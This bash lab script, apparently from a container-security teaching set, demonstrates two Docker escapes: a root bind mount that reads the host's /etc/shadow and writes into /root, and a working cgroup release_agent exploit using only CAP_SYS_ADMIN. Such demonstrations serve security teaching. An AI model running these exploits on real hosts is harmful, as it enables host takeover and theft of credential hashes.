#!/usr/bin/env bash
# =============================================================================
# 场景3：危险的绑定挂载 / 多余的 capabilities
# 3A) 启动时 -v /:/host —— 不需要任何特权或 capability，直接读写整个宿主
# 3B) 仅 --cap-add=SYS_ADMIN —— 一个多余能力就足以用 release_agent 逃逸
# 用法： sudo ./run.sh
# =============================================================================
set -euo pipefail
cd "$(dirname "$0")"
# shellcheck source=../../scripts/lib.sh
. ../../scripts/lib.sh

require_root
ensure_docker
ensure_image "$ALPINE_IMG"
plant_host_proof

# -----------------------------------------------------------------------------
step "场景3A：危险的 -v 绑定挂载（无需任何特权/capability）"
echo "触发命令： docker run --rm -v /:/host $ALPINE_IMG ..."
rm -f /root/escape_via_bind.txt
docker run --rm -v /:/host "$ALPINE_IMG" sh -c "
  echo '[容器内] 没有 --privileged、没加任何 cap，只是启动时 -v /:/host。'
  echo '[容器内] 读宿主 /etc/shadow 前两行（拿到宿主账号哈希）：'
  head -2 /host/etc/shadow
  echo '[容器内] 读宿主标记文件：'\$(cat /host${HOST_PROOF})
  echo escaped-via-bind-mount-\$(date +%s) > /host/root/escape_via_bind.txt
  echo '[容器内] 已向宿主 /root 写入 escape_via_bind.txt'
"
step "宿主侧验证（3A）"
[ -f /root/escape_via_bind.txt ] \
  && ok "宿主上出现容器写入的文件： $(cat /root/escape_via_bind.txt)" \
  || err "未发现逃逸文件"

# -----------------------------------------------------------------------------
step "场景3B：对照实验 —— 一个多余的 capability 就够了"

echo "--- 对照①：默认容器（无 SYS_ADMIN）尝试挂 cgroup 会被拒绝 ---"
docker run --rm "$ALPINE_IMG" sh -c '
  mkdir -p /tmp/cg
  mount -t cgroup -o rdma cgroup /tmp/cg 2>&1 || true
  echo "默认容器 CapEff：$(grep CapEff /proc/self/status | awk "{print \$2}")"
' || true

echo
echo "--- 对照②：仅 --cap-add=SYS_ADMIN（seccomp 仍为默认，未关闭）即可 release_agent 逃逸 ---"
echo "触发命令： docker run --rm --cap-add=SYS_ADMIN $ALPINE_IMG <release_agent 利用脚本>"
rm -f /root/cap_escape_pwned.txt
docker run --rm --cap-add=SYS_ADMIN "$ALPINE_IMG" sh -c '
set -e
echo "[容器内] CapEff：$(grep CapEff /proc/self/status | awk "{print \$2}") （比默认多了 CAP_SYS_ADMIN 位）"
echo "[容器内] Seccomp 状态：$(grep Seccomp: /proc/self/status | awk "{print \$2}") （2=仍启用默认过滤，并未关闭）"
mkdir -p /tmp/cg
mount -t cgroup -o rdma cgroup /tmp/cg 2>/dev/null || mount -t cgroup -o memory cgroup /tmp/cg
mkdir -p /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
host_path=$(grep " / .*upperdir" /proc/self/mountinfo | sed "s/.*upperdir=\([^,]*\).*/\1/" | head -1)
echo "[容器内] 容器 rootfs 宿主路径：$host_path"
echo "$host_path/cmd" > /tmp/cg/release_agent
printf "#!/bin/sh\necho cap-sysadmin-escape-\$(hostname)-\$(date +%%s) > /root/cap_escape_pwned.txt\n" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"
sleep 1
echo "[容器内] 已触发 release_agent"
'
sleep 1
step "宿主侧验证（3B）"
[ -f /root/cap_escape_pwned.txt ] \
  && ok "仅靠一个 SYS_ADMIN 能力即在宿主执行命令成功： $(cat /root/cap_escape_pwned.txt)" \
  || err "release_agent 未触发"

echo
warn "实验完成。运行 ../../scripts/cleanup.sh 清理证据文件。"
